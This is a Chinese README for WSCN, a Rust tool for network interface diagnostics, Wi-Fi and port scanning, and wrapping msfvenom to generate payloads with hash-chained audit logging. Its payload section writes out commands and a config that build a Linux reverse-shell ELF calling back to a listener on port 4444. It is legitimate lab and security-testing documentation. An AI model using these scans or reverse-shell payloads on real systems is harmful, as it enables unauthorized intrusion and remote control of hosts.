# WSCN (0.6.0) 使用说明书

**WSCN** 是一个**零外部 Rust 依赖**的授权实验室网络扫描与接口诊断命令行工具，使用 **Rust（Edition 2021，最低要求 Rust 1.70）** 编写，采用 MIT 许可证。

> ⚠️ **合规声明**：本工具仅用于**经过明确授权的实验室/内网测试环境**。`payload` 子命令中的 `--auth-ref` 仅为写入审计日志的自声明标签，不构成外部授权验证。请严格遵守所在地区法律法规与授权范围。

---

## 目录

- [一、项目结构与模块职责](#一项目结构与模块职责)
- [二、构建、安装与升级](#二构建安装与升级)
- [三、子命令使用说明](#三子命令使用说明)
  - [通用选项](#通用选项)
  - [1. `wscn net | iface | info` — 网络接口与路由诊断](#1-wscn-net--iface--info--网络接口与路由诊断)
  - [2. `wscn wifi` — 无线接入点扫描](#2-wscn-wifi--无线接入点扫描)
  - [3. `wscn scan` — TCP/UDP 端口扫描与服务识别](#3-wscn-scan--tcpudp-端口扫描与服务识别)
  - [4. `wscn payload` — 显式参数 Payload 生成与哈希链审计](#4-wscn-payload--显式参数-payload-生成与哈希链审计)
- [四、核心实现原理与技术栈](#四核心实现原理与技术栈)
- [五、外部系统命令依赖](#五外部系统命令依赖)
- [六、测试与质量保障](#六测试与质量保障)

---

## 一、项目结构与模块职责

项目采用极简的单 crate 模块化结构，`Cargo.toml` 中 `[dependencies]` 为空，所有核心逻辑均基于 Rust 标准库实现。

| 文件路径 | 作用与职责 | 核心实现方式 |
| --- | --- | --- |
| `Cargo.toml` | 包元数据定义（名称 `wscn`、版本 `0.6.0`、Edition 2021、MIT、MSRV 1.70，零第三方依赖） | Cargo 清单 |
| `roll.sh` | 一键离线测试、编译 Release 二进制、备份旧版本（`wscn.bak`）并安装到 `${PREFIX:-/usr/local}/bin/wscn` | Bash 脚本（`set -euo pipefail`、`cargo test --offline`、`cargo build --release --offline`、`install`） |
| `src/main.rs` | 程序入口、命令行子命令分发、全局帮助（`-h`/`--help`）与版本号（`-V`/`--version`）输出、统一错误退出码处理 | `std::env::args` 与模式匹配 |
| `src/net.rs` | 本机 IPv4/IPv6 地址、路由表及网卡链路检查，并按接口前缀给出用途分类与扫描提示 | 调用系统命令 `ip`（`-4 addr`、`-6 addr`、`-4 route`、`-6 route show table all`、`-o link`）并解析文本 |
| `src/wifi.rs` | 扫描周边 Wi-Fi 接入点（BSSID、SSID、信号强度、信道、频率），支持文本与 JSON 输出 | 优先调用 `nmcli`（实时重扫 → 缓存回退），失败后回退 `iw dev` + `iw dev <iface> scan` |
| `src/scan.rs` | 并发 TCP/UDP CIDR 扫描器，支持服务识别、Banner 抓取、TLS 1.2/1.3 握手探测、状态统计与 JSON 输出 | `std::net`（`TcpStream`/`UdpSocket`）+ `std::thread` 线程池 + `AtomicUsize`/`AtomicBool` + `mpsc::channel` |
| `src/payload.rs` | 显式参数/配置文件驱动的 `msfvenom` 封装，含严格校验、交互确认、防覆盖原子发布及审计记录 | `std::process::Command`、`HashMap` INI 解析、Unix 硬链接 no-clobber / `rename`、`TempGuard` RAII 清理 |
| `src/util.rs` | 通用底层工具库：命令执行状态分类、JSON 字符串转义、UTC 时间格式化、SHA-256 哈希、审计日志哈希链写入与校验 | 纯 Rust 实现 FIPS 180-4 SHA-256、Howard Hinnant 日历算法、JSONL 哈希链、权限 `0600` 文件控制 |
| `tests/integration.rs` | 端到端集成测试，验证 CLI 参数、IPv4/IPv6 回环 TCP/TLS 1.3/UDP 扫描、错误处理与 `payload --dry-run` | Rust 集成测试框架 + 本地 Mock TCP/UDP 服务端 |

---

## 二、构建、安装与升级

### 方式一：使用 `roll.sh` 一键部署（推荐）

脚本会在当前目录执行离线测试和 Release 编译，自动备份已有二进制为 `wscn.bak`，并安装到 `/usr/local/bin/wscn`（可通过 `PREFIX` 环境变量覆盖）：

```bash
./roll.sh
# 或指定自定义安装前缀：
PREFIX="$HOME/.local" ./roll.sh
```

### 方式二：手动构建与安装

```bash
cargo test
cargo build --release
install -m 0755 target/release/wscn /usr/local/bin/wscn
```

验证安装：

```bash
wscn --version
# 输出: wscn 0.6.0
```

---

## 三、子命令使用说明

### 通用选项

```text
wscn -h | --help             查看帮助信息（也支持 wscn <subcommand> --help）
wscn -V | --version          查看版本号
```

---

### 1. `wscn net | iface | info` — 网络接口与路由诊断

#### 作用
查看本机 IPv4/IPv6 网络接口地址、IPv4 路由表、IPv6 路由表（前 8 条），并根据网卡名称自动分类，提示哪些网段适合授权扫描、哪些属于蜂窝/VPN/虚拟桥接网卡；同时检查是否存在无线网卡，提前提示 `wifi` 命令是否可能不可用。

#### 用法
```bash
wscn net
# 等价别名：
wscn iface
wscn info
```

#### 接口分类规则
| 接口前缀 / 名称 | 分类说明 |
| --- | --- |
| `lo` | loopback（回环接口） |
| `rmnet*`、`ccmni*` | cellular CGNAT（蜂窝网络，禁止盲扫） |
| `tun*`、`wg*`、`ppp*`、`tailscale*` | VPN tunnel（建议显式指定实验 CIDR） |
| `wlan*`、`wlp*`、`wlx*`、`wlo*`、`wls*` | WiFi LAN（可扫描授权 CIDR） |
| `eth*`、`enp*`、`eno*`、`ens*`、`enx*` | Ethernet LAN（可扫描授权 CIDR） |
| `docker*`、`br-*`、`veth*`、`virbr*` | virtual/bridge interface（需确认实验范围） |
| `usb*`、`rndis*` | USB network interface |
| 其他 | other |

#### 实现细节
- 自动去掉网卡名中的 `@ifN` 后缀（例如 `veth1234@if5` → `veth1234`），避免误判。
- 通过精确前缀匹配判断无线网卡，避免 `alias mywlanbridge` 这类子串误报。
- 对 `ip` 命令缺失（未安装 `iproute2`）或权限拒绝（SELinux/受限容器）返回清晰的错误信息。

---

### 2. `wscn wifi` — 无线接入点扫描

#### 作用
列出周围可见的 Wi-Fi AP，包括 BSSID、SSID（隐藏网络显示 `<hidden>`）、信号强度及单位、信道和频率（MHz）。

#### 用法
```bash
wscn wifi            # 文本表格输出
wscn wifi --json     # JSON 数组输出
```

#### 工具回退策略
1. 优先执行 `nmcli -t -f BSSID,SSID,SIGNAL,CHAN,FREQ device wifi list --rescan yes`（信号单位为 `%` / `percent`）。
2. 若 `nmcli` 存在但实时重扫失败（例如无 root / polkit 受限），自动回退到 `--rescan no` 读取缓存结果。
3. 若 `nmcli` 不可用或全部失败，自动回退到 `iw dev` 枚举接口（优先 `wl*` 网卡）并执行 `iw dev <iface> scan`（信号单位为 `dBm` / `dbm`），按 `BSSID + freq` 去重。
4. 区分“扫描成功但 0 个 AP”与“所有网卡扫描均失败”，并在缺失命令或无权限时给出针对性提示（如 PRoot/Termux/无特权容器限制）。

#### JSON 输出字段
```json
[
  {
    "bssid": "AA:BB:CC:DD:EE:FF",
    "ssid": "Lab:WiFi",
    "hidden_ssid": false,
    "signal": 72,
    "signal_unit": "percent",
    "channel": 6,
    "freq_mhz": 2437
  }
]
```

#### 实现细节
- 完整支持 2.4 GHz（信道 1–14）、5 GHz（5000–5900 MHz）、6 GHz（5935 MHz 信道 2 及 5955–7115 MHz）频率到信道的换算。
- 正确解析 `nmcli` 转义冒号（`\:`）和 `iw` 十六进制转义 UTF-8 SSID（如 `\xe4\xb8\xad\xe6\x96\x87`）及全零隐藏 SSID（`\x00...`）。
- 对 `nmcli` 与 `iw` 的信号单位做了明确分离（`percent` vs `dbm`），避免混淆。

---

### 3. `wscn scan` — TCP/UDP 端口扫描与服务识别

#### 作用
对指定的 IPv4 或 IPv6 CIDR 网段执行高并发 TCP Connect 扫描或 UDP 探测，支持常见端口预设、自定义端口/范围、全端口扫描、服务协议识别、Banner 抓取以及非开放端口状态展示。

#### 完整参数
| 参数 | 必填 | 默认值 | 说明 / 合法范围 |
| --- | --- | --- | --- |
| `--cidr <C>` | 是 | — | 目标网段，支持 IPv4/IPv6 CIDR（如 `192.168.1.0/24`、`::1/128`）；非规范主机位会自动按网络地址掩码处理 |
| `--ports <top\|list>` | 否 | `22,80,443` | 端口规格：`top`（28 个常见端口），或逗号分隔的端口/区间（如 `22,80,8000-8010`），自动去重 |
| `--all-ports` | 否 | 关闭 | 扫描全部 1–65535 端口（若同时指定 `--ports`，会发出警告并使用 `--all-ports`） |
| `--udp` | 否 | 关闭 | 切换为 UDP 探测模式（默认是 TCP） |
| `--timeout-ms <ms>` | 否 | `500` | 单次连接/读写超时（`1..=60000`） |
| `--concurrency <n>` | 否 | `128` | 并发工作线程数（`1..=512`） |
| `--banner-ms <ms>` | 否 | `450` | TCP Banner 读取总超时（`120..=1500`，仅在未指定 `--no-banner` 时校验） |
| `--no-banner` | 否 | 关闭 | 禁用 TCP Banner 抓取与主动协议探测，加快扫描速度 |
| `--show-state` | 否 | 关闭 | 除 `open` 外，同时输出非开放状态（最多保留 `10000` 条非开放记录以防内存膨胀，超出时给出警告） |
| `--json` | 否 | 关闭 | 将结果以 JSON 数组输出到 stdout；汇总信息输出到 stderr |

#### 内置安全预算与上限
| 常量 | 数值 | 说明 |
| --- | --- | --- |
| `MAX_HOSTS` | `4,096` | 单次普通扫描最大主机数 |
| `MAX_PROBES` | `2,000,000` | 单次扫描最大总探测次数（主机数 × 端口数） |
| `MAX_SHOW_STATE_ENTRIES` | `10,000` | `--show-state` 最多输出的非开放条目数 |

> 在 `--all-ports` 模式下，单次最大主机数自动受 `MAX_PROBES / 65535` 约束（约 30 台主机）。

#### `top` 端口预设（共 28 个）
`21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1521, 2049, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 11211, 27017`

#### 端口状态枚举
- `open`：TCP 连接成功 / UDP 收到回复
- `closed`：收到 `ECONNREFUSED`
- `filtered`：TCP 超时（`ETIMEDOUT`）
- `open|filtered`：UDP 超时无响应（可能开放或被防火墙过滤）
- `unreachable`：`ENETDOWN` / `ENETUNREACH` / `EHOSTDOWN` / `EHOSTUNREACH`
- `unknown`：`EMFILE`/`ENFILE`（文件描述符耗尽时会提示降低 `--concurrency`）、`EPERM`/`EACCES` 或其他错误

#### 主动探测与服务识别能力
- **HTTP**（`80, 3000, 5000, 8000, 8008, 8080, 8081, 8888, 9000`）：发送 `HEAD / HTTP/1.0` 并提取状态行。
- **TLS/HTTPS**（`443, 465, 636, 853, 989, 990, 993, 995, 8443, 9443`）：发送纯手工构造的标准 **TLS 1.2/1.3 ClientHello**（含 `supported_versions`、`supported_groups`、`signature_algorithms`、`ec_point_formats` 扩展及现代 ECDHE/AEAD 密码套件），解析 `ServerHello` 并识别协商版本（`tls (1.3)` / `tls (1.2)` / `tls (1.1)` / `tls (1.0)` / `tls (ssl3)` / `tls (alert)`）。
- **Redis**（`6379`）：发送 `PING\r\n` 识别 `+PONG` / `-NOAUTH`。
- **PostgreSQL**（`5432`）：发送 8 字节 SSLRequest 探测包识别响应。
- **SSH / FTP / SMTP / POP3 / IMAP / MySQL**：通过连接后 Banner 指纹识别，并支持多行 `220-` 响应。
- **UDP 探测**：针对 `53`（DNS 根域 `IN A .` 查询）和 `123`（NTPv3 客户端请求）发送标准协议报文，其余端口发送空负载。
- **Banner 安全清洗**：自动剥离 ANSI CSI/OSC/Fe 转义序列，过滤不可打印控制字符并截断至 140 字符，防止终端注入或乱码。

#### 常见用法示例
```bash
# 扫描授权网段的常见 28 个端口
wscn scan --cidr 192.168.10.0/24 --ports top

# 扫描指定端口并展示所有端口状态（含 closed/filtered），输出 JSON
wscn scan --cidr 127.0.0.1/32 --ports 22,80,443,8080 --show-state --json

# 快速 TCP 全端口扫描（关闭 Banner，调整超时和并发）
wscn scan --cidr 10.0.0.5/32 --all-ports --no-banner --timeout-ms 200 --concurrency 256

# UDP 探测 DNS 与 NTP 服务
wscn scan --cidr 192.168.10.0/24 --ports 53,123 --udp --timeout-ms 400

# IPv6 回环地址扫描
wscn scan --cidr ::1/128 --ports 80,443 --json
```

#### JSON 输出示例
stdout：
```json
[
  {"addr":"127.0.0.1:22","port":22,"proto":"tcp","open":true,"state":"open","service":"ssh (SSH-2.0-OpenSSH)","banner":"SSH-2.0-OpenSSH"}
]
```
stderr：
```text
summary (tcp): 1 probes in 12ms | open=1 closed=0 filtered=0 open|filtered=0 unreachable=0 unknown=0
```

---

### 4. `wscn payload` — 显式参数 Payload 生成与哈希链审计

#### 作用
对 `msfvenom` 的安全封装：强制要求**显式参数或配置文件**（拒绝 `--auto` / `--from-stdin`）、强制指定目标 CIDR 与授权引用标签、支持 `--dry-run` 预演、交互式确认、先写临时文件再原子发布（默认防覆盖 no-clobber）、计算输出文件 SHA-256，并写入防篡改哈希链 JSONL 审计日志。

#### 完整参数
| 参数 | 必填 | 默认值 | 说明 |
| --- | --- | --- | --- |
| `--config <file>` | 二选一 | — | 从 INI 配置文件读取 Payload 参数（使用 `--config` 时禁止再通过 CLI 覆盖 Payload 相关参数） |
| `--payload <p>` | 二选一 | — | Payload 名称（如 `linux/x64/shell_reverse_tcp`） |
| `--lhost <h>` | 是（无 config） | — | 回连 IP（IPv4/IPv6）或合法主机名 |
| `--lport <port>` | 是（无 config） | — | 回连端口（`1..=65535`） |
| `--format <f>` | 否 | `raw` | 输出格式（禁止路径分隔符与 `..`） |
| `--arch <a>` | 否 | — | 架构（传递给 `-a`） |
| `--platform <plat>` | 否 | — | 平台（传递给 `--platform`） |
| `--encoder <e>` | 否 | — | 编码器（传递给 `-e`） |
| `--iterations <n>` | 否 | — | 编码迭代次数（`1..=1000`，传递给 `-i`） |
| `--target-cidr <C>` | **是** | — | 目标网段 CIDR（必须显式传入，绝不自动从 `scan` 结果读取） |
| `--auth-ref <ref>` | **是** | — | 授权引用标签；优先级：`--auth-ref` → 环境变量 `WSCN_AUTH_REF` → 配置文件 `audit.authorization_ref` |
| `--operator <op>` | 否 | `$USER` / `unknown` | 操作者标识，写入审计日志 |
| `--out <path>` | 否 | `payload_<ts>.<fmt>` | 输出路径，文件名中支持 `{sha8}`（文件 SHA-256 前 8 位，禁止出现在目录名中） |
| `--overwrite` | 否 | 关闭 | 允许覆盖已存在的输出文件（默认使用原子硬链接 no-clobber 拒绝覆盖） |
| `--log <path>` | 否 | `~/.local/state/wscn/audit.log` | 审计日志路径 |
| `--dry-run` | 否 | 关闭 | 仅做参数校验并打印将执行的命令，不运行 `msfvenom`、不写文件 |
| `--yes` | 否 | 关闭 | 跳过 `[y/N]` 交互确认 |

#### 配置文件（INI）格式与支持的键
支持 UTF-8 BOM、整行及行内注释（`#` / `;`）、单双引号与转义（`\\` `\"` `\'` `\n` `\r` `\t`），且严格拒绝未知键、重复键与非法节名。

允许的配置键：
- `[payload]`：`payload`、`format`、`arch`、`platform`（也支持顶层同名无节键）
- `[encoder]`：`name`（或顶层 `encoder`）、`iterations`
- `[lhost]`：`address`（或顶层 `lhost`）、`port`（或顶层 `lport`）
- `[audit]`：`authorization_ref`、`log_path`
- `[output]`：`path`（或顶层 `output`）、`name_template`（支持 `{timestamp}` 占位符）

示例 `lab.ini`：
```ini
[payload]
payload = "linux/x64/shell_reverse_tcp"
format = "elf"

[lhost]
address = "10.0.0.10"
port = 4444

[audit]
authorization_ref = "LAB-TICKET-2026-001"
log_path = "~/.local/state/wscn/audit.log"

[output]
name_template = "lab_payload_{timestamp}_{sha8}.elf"
```

#### 安全与审计机制
1. **防参数注入与路径遍历**：禁止以 `-` 开头的 token/host/format，禁止 `..`，禁止控制字符和 NUL。
2. **执行前审计可写性预检**：在调用 `msfvenom` 之前检查审计日志目标不是符号链接且父目录可创建/写入，失败则提前退出。
3. **原子发布与防覆盖**：
   - 先创建权限 `0600` 的唯一临时文件（`.wscn_tmp_<pid>_<nanos>_<seq>`），`TempGuard` 确保异常退出时自动清理。
   - 发布前执行 `sync_all()` 落盘。
   - 默认（无 `--overwrite`）：Unix 上使用 `fs::hard_link` 实现原子 no-clobber，若目标已存在则报错且绝不覆盖。
   - 指定 `--overwrite`：使用 `fs::rename` 原子替换。
4. **防篡改哈希链审计日志（JSONL）**：
   - 文件权限强制 `0600`，拒绝写入符号链接或非常规文件，每次写入后 `flush` + `sync_all`。
   - 每条记录格式如下，首条 `prev_sha256` 为 `"genesis"`，后续条目链接上一条的 `entry_sha256`，`entry_sha256 = SHA256(prev_sha256 + "\n" + event_json)`：
   ```json
   {"prev_sha256":"genesis","entry_sha256":"<hex>","event":{"ts":"2026-12-27T08:00:00Z","operator":"tester","action":"payload.generate","success":true,"target_cidr":"127.0.0.1/32","authorization_ref":"LAB-001","auth_ref_verified":false,"payload":"linux/x64/shell_reverse_tcp","format":"elf","lhost":"127.0.0.1","lport":4444,"output_file":"out.elf","output_sha256":"<hex>"}}
   ```

#### 常见用法示例
```bash
# 仅校验参数并预演命令（不执行 msfvenom）
wscn payload \
  --payload linux/x64/shell_reverse_tcp \
  --lhost 10.0.0.10 --lport 4444 \
  --format elf \
  --target-cidr 10.0.0.0/24 \
  --auth-ref LAB-2026-001 \
  --dry-run

# 使用配置文件生成，并将 SHA-256 前 8 位嵌入文件名
wscn payload \
  --config lab.ini \
  --target-cidr 10.0.0.0/24 \
  --out ./artifacts/test_{sha8}.elf \
  --yes
```

---

## 四、核心实现原理与技术栈

- **语言与依赖**：纯 Rust（Edition 2021，MSRV 1.70），**零第三方 Cargo crate**，便于在离线/隔离的实验环境中审计与编译。
- **并发模型**：`src/scan.rs` 基于固定大小 `std::thread` 线程池，使用原子索引（`AtomicUsize::fetch_add`）无锁分发任务，结果通过 `mpsc::channel` 汇总后按 `(IP, Port)` 排序输出；对线程创建失败与 panic 均做了优雅收尾。
- **原生 TLS 1.2/1.3 探测**：无需 OpenSSL/rustls，直接在 `src/scan.rs` 中构造标准的 TLS ClientHello 字节流并解析 ServerHello `supported_versions`（`0x002b`）扩展。
- **密码学与时间工具**：`src/util.rs` 内置纯 Rust 流式 **FIPS 180-4 SHA-256** 实现（已通过 NIST 测试向量校验，包括空串、`abc` 及 100 万字节 `'a'`）和基于 **Howard Hinnant `civil_from_days`** 算法的 RFC 3339 UTC 时间格式化函数。
- **JSON 序列化与安全转义**：`src/util.rs` 的 `esc()` 函数对双引号、反斜杠及 `< 0x20` 控制字符做标准 JSON 转义，确保所有输出和审计日志合法。

---

## 五、外部系统命令依赖

虽然 Rust 编译期零依赖，但部分子命令在运行时需要调用宿主机工具：

| 子命令 | 运行时调用的系统命令 | 缺失/受限时的行为 |
| --- | --- | --- |
| `wscn net` | `ip`（来自 `iproute2`） | 返回明确错误或警告（提示安装 `iproute2` 或受限环境/SELinux 限制） |
| `wscn wifi` | `nmcli`（NetworkManager）或 `iw` | 先尝试 `nmcli`（含缓存回退），再尝试 `iw`，均失败则输出分类诊断与环境提示 |
| `wscn scan` | **无**（纯 Rust socket 实现） | 仅受宿主机网络连通性与文件描述符上限影响 |
| `wscn payload` | `msfvenom`（仅非 `--dry-run` 时） | 执行失败或命令不存在时会清理临时文件，并将错误记录到审计日志 |

---

## 六、测试与质量保障

运行全部单元测试与端到端集成测试：

```bash
cargo test
```

测试覆盖范围包括：
- **`src/net.rs` 单元测试**：现代 Linux 网卡名分类、`@ifN` 规范化、IPv4/IPv6 地址解析、防子串误报。
- **`src/wifi.rs` 单元测试**：`nmcli` 百分比与 `iw` dBm 单位区分、2.4/5/6 GHz 信道边界、隐藏 SSID 与 UTF-8 转义解码、空结果与失败区分、命令错误分类。
- **`src/scan.rs` 单元测试**：参数范围校验、CIDR 解析与掩码、IPv4/IPv6 溢出保护、端口去重与异常拒绝、ANSI CSI/OSC 清洗、多协议指纹识别、TLS ClientHello/ServerHello 报文构造与解析、IO 错误状态映射。
- **`src/payload.rs` 单元测试**：INI 解析（BOM、注释、引号转义、拒绝异常/重复/未知键）、防注入/路径遍历校验、`auth_ref` 回退优先级、`TempGuard` 清理、原子发布与 no-clobber / `--overwrite` 语义、`--dry-run`。
- **`src/util.rs` 单元测试**：JSON 转义、SHA-256 NIST 向量校验、短横线开头文件名哈希、UTC 闰年边界、审计日志 `0600` 权限、符号链接拒绝、哈希链校验与篡改检测。
- **`tests/integration.rs` 集成测试**：CLI 帮助/版本/未知子命令、IPv4 回环 SSH/TLS 1.3/closed 扫描、IPv6 回环 HTTP 扫描、UDP 回环响应检测、非法输入拒绝、无 PATH 环境下 `wifi` 诊断、`payload --dry-run`。
